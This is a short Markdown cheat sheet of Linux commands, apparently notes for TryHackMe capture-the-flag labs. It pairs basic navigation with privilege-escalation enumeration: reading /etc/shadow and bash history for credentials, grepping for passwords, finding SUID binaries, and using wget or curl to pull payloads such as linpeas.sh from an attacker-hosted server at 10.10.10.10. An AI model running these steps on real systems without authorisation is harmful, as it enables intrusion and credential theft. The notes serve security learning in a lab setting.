# Linux (THM Notes)

## Useful navigation
```bash
pwd
ls -la
cd /path
```
- Why: where you are; list hidden files; move quickly.

## Reading files
```bash
cat file
less file
head -n 20 file
tail -n 50 file
```
- Why: view content fast; `less` for big files.

## Find stuff
```bash
find / -name "flag.txt" 2>/dev/null
```
- Why: locate files; suppress permission noise.

```bash
grep -Rni "password" . 2>/dev/null
```
- Why: search recursively; `-n` line numbers; `-i` ignore case.

```bash
which python3
```
- Why: confirm tool exists + path.

## Permissions basics
- `rwx` per **user/group/other**
- `SUID` (`s`) runs as file owner (often root) → privesc target

```bash
id
whoami
groups
```
- Why: know current privileges + groups.

```bash
sudo -l
```
- Why: see allowed sudo commands (common privesc).

## Processes & services
```bash
ps aux
```
- Why: spot running services/credentials in args.

```bash
ss -tulpn
```
- Why: list listening ports + owning process.

## Cron
```bash
cat /etc/crontab
ls -la /etc/cron.*
```
- Why: find scheduled jobs; look for writable scripts.

## Interesting files
```bash
cat /etc/passwd
cat /etc/shadow
```
- Why: users + password hashes (shadow needs root).

```bash
cat ~/.bash_history
```
- Why: find commands, creds, endpoints.

```bash
cat /etc/hosts
```
- Why: custom name mappings; internal targets.

## File transfers (common)
```bash
python3 -m http.server 8000
```
- Why: quick web server to host tools.

```bash
wget http://10.10.10.10:8000/linpeas.sh -O /tmp/linpeas.sh
```
- Why: download payloads/tools.

```bash
curl -o /tmp/file http://10.10.10.10:8000/file
```
- Why: alternate downloader.

## Quick privesc checks
```bash
uname -a
cat /etc/os-release
```
- Why: kernel + distro version (exploit matching).

```bash
find / -perm -4000 -type f 2>/dev/null
```
- Why: find SUID binaries.

```bash
getcap -r / 2>/dev/null
```
- Why: capabilities-based privesc.

## Archives
```bash
tar -czf out.tgz dir/
tar -xzf out.tgz
```
- Why: pack/unpack files for transfer.